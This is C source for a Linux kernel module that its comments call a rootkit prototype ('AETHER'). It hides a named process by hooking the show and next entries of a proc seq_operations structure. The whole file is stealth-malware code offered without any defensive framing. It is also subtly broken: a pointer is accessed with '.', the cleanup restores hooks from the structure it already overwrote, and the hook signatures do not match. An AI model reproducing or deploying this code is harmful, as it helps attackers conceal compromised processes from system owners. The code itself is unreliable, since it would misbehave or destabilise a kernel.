#include "hide.h"
#include <linux/proc_fs.h>
#include <linux/seq_file.h>
#include <linux/sched.h>
#include <linux/string.h>

// Global variables to store original function pointers
static struct seq_operations *orig_seq_ops;
static int (*orig_get_next)(struct seq_file *, void *);

// Flag to track if we are currently iterating (to avoid infinite loops)
static atomic_t is_hiding = ATOMIC_INIT(0);

/**
 * Hooked version of proc_pid_readdir (simplified concept)
 * We intercept the directory reading operation.
 */
static int hooked_seq_show(struct seq_file *m, void *v) {
    // Check if the current entry matches our hidden criteria
    if (atomic_read(&is_hiding)) {
        return 0; // Skip this entry entirely
    }
    
    // Call the original function
    return orig_seq_ops.show(m, v);
}

/**
 * Hooked version of get_next in seq_operations
 * This allows us to filter out specific PIDs or names during iteration.
 */
static void *hooked_get_next(struct seq_file *m, void *v) {
    struct task_struct *task;
    
    // If v is NULL, it's the start
    if (!v) {
        atomic_set(&is_hiding, 1);
        v = m->op->start(m);
        atomic_set(&is_hiding, 0);
        
        if (!v) return NULL;
        
        while ((v = m->op->next(m, v))) {
            task = (struct task_struct *)v;
            // Hide ourselves
            if (task && strcmp(task->comm, HIDDEN_PROCESS_NAME) == 0) {
                continue; // Skip this one
            }
            break;
        }
        return v;
    }
    
    // Standard next behavior
    return m->op->next(m, v);
}

// Helper to find the original seq_operations structure
// In a real scenario, we'd parse the kernel symbols more robustly
static struct seq_operations *find_original_seq_ops(void) {
    // Placeholder: In a real rootkit, we'd resolve the symbol address
    // For this prototype, we assume we can access the global 'proc_seq_operations'
    extern struct seq_operations proc_seq_operations;
    return &proc_seq_operations;
}

int hide_init(void) {
    struct seq_operations *ops = find_original_seq_ops();
    if (!ops) {
        printk(KERN_ERR "[AETHER] Could not find seq_operations.\n");
        return -EINVAL;
    }
    
    orig_seq_ops = ops;
    
    // Backup original functions
    void *orig_show = ops->show;
    void *orig_start = ops->start;
    void *orig_next = ops->next;
    void *orig_stop = ops->stop;
    
    // Replace with our hooks
    ops->show = hooked_seq_show;
    ops->next = hooked_get_next;
    
    DPRINTK("Hide layer active. Process '%s' is now ghosted.\n", HIDDEN_PROCESS_NAME);
    return 0;
}

void hide_cleanup(void) {
    struct seq_operations *ops = find_original_seq_ops();
    if (ops) {
        // Restore original functions
        ops->show = orig_seq_ops->show;
        ops->next = orig_seq_ops->next;
        DPRINTK("Hide layer removed.\n");
    }
}